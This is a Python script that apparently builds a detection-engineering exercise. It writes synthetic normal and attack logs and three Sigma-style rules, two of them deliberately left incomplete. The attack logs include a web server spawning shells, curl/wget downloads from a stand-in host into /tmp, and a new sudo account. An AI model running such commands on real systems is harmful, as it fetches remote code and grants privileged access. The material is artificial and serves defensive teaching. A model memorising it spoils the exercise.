import json, os, random, sys
from datetime import datetime, timedelta
out = sys.argv[1]; os.makedirs(out, exist_ok=True); os.chdir(out)
R = random.SystemRandom()
t0 = datetime(2026, 12, 22, 0, 0)
when = lambda: (t0 + timedelta(seconds=R.randint(0, 86000))).strftime("%Y-%m-%dT%H:%M:%SZ")
hosts = [f"srv-{i:02d}" for i in range(1, 9)]
def P(user, parent, program, command): return dict(time=when(), host=R.choice(hosts), user=user, parent=parent, program=program, command=command)
def W(page, status, address=None): return dict(time=when(), address=address or f"192.0.2.{R.randint(2, 250)}", method="GET", page=page, status=status)
def save(name, rows):
    rows.sort(key=lambda r: r["time"])
    open(name, "w").write("".join(json.dumps(dict(id=i, **r)) + "\n" for i, r in enumerate(rows)))

def daily():
    r = []
    for _ in range(300): r.append(P(R.choice(["mia", "leo", "sara"]), "/bin/bash", *R.choice([("/usr/bin/ls", "ls -la"), ("/usr/bin/vim", "vim notes.txt"), ("/usr/bin/grep", "grep ERROR app.log"), ("/usr/bin/cat", "cat README")])))
    for _ in range(60): r.append(P("root", "/usr/sbin/cron", "/bin/sh", R.choice(["sh -c /usr/local/bin/rotate.sh", "sh -c 'run-parts /etc/cron.hourly'"])))
    for _ in range(25): r.append(P("www", "/usr/bin/java", "/usr/bin/convert", f"convert photo-{R.randint(1, 900)}.png small.png"))
    for _ in range(30): r.append(P(R.choice(["mia", "leo"]), "/bin/bash", "/usr/bin/curl", R.choice(["curl https://api.lantern.example/status", "curl -I https://lantern.example", "curl -o report.pdf https://files.lantern.example/report.pdf"])))
    for _ in range(12): r.append(P("root", "/opt/hr/sync.sh", "/usr/sbin/useradd", f"useradd -m new-colleague-{R.randint(10, 99)}"))
    for _ in range(9): r.append(P(R.choice(["mia", "leo"]), "/bin/bash", "/usr/bin/ls", "ls /tmp/"))
    return r
def visits():
    r = [W(R.choice(["/", "/products", "/contact", "/docs/backup-guide", "/img/logo.png"]), 200) for _ in range(500)]
    r += [W(p, 404) for p in ["/backup.sql", "/site.zip", "/db.bak", "/old.zip", "/dump.sql"] * 6]
    r += [W("/downloads/catalogue.zip", 200) for _ in range(40)] + [W("/downloads/manual.zip", 200) for _ in range(20)]
    return r
save("normal-process.jsonl", daily()); save("normal-web.jsonl", visits())
n = R.randint(3, 9)
shells = [P("www", "/usr/bin/java", R.choice(["/bin/sh", "/bin/bash"]), R.choice(["sh -c id", "sh -c 'uname -a'", "bash -c whoami", "sh -c 'ls /home'"])) for _ in range(n)]
srv = f"198.51.100.{R.randint(2, 250)}"
downloads = [P("www", "/bin/sh", "/usr/bin/curl", f"curl -s http://{srv}/a -o /tmp/.a"), P("www", "/bin/sh", "/usr/bin/wget", f"wget -q http://{srv}/b -O /tmp/b.sh")]
accounts = [P("root", "/bin/bash", "/usr/sbin/useradd", "useradd -m -G sudo helpdesk2")]
save("attack-process.jsonl", daily() + shells + downloads + accounts)
save("attack-web.jsonl", visits() + [W(p, 200, "203.0.113.9") for p in ["/old/site.zip", "/dump.sql", "/config.bak"]])

open("example.yml", "w").write("""title: The website starts a shell
description: A website shows pages. It has no reason to open a terminal.
logsource:
  category: process
detection:
  selection:
    parent|endswith: '/java'
    program|endswith:
      - '/sh'
      - '/bash'
  condition: selection
level: high
""")
open("download.yml", "w").write("""title: Something is downloaded into the temporary folder
logsource:
  category: process
detection:
  selection:
    program|endswith:
      - '/curl'
      - # another program that downloads: which one did the attacker use?
    command|contains: # which folder?
  condition: selection
level: medium
""")
open("account.yml", "w").write("""title: A new account
description: It works, but it also warns about the program of Human Resources, every day.
logsource:
  category: process
detection:
  selection:
    program|endswith: '/useradd'
  condition: selection
level: medium
""")
print(f"example={n}")
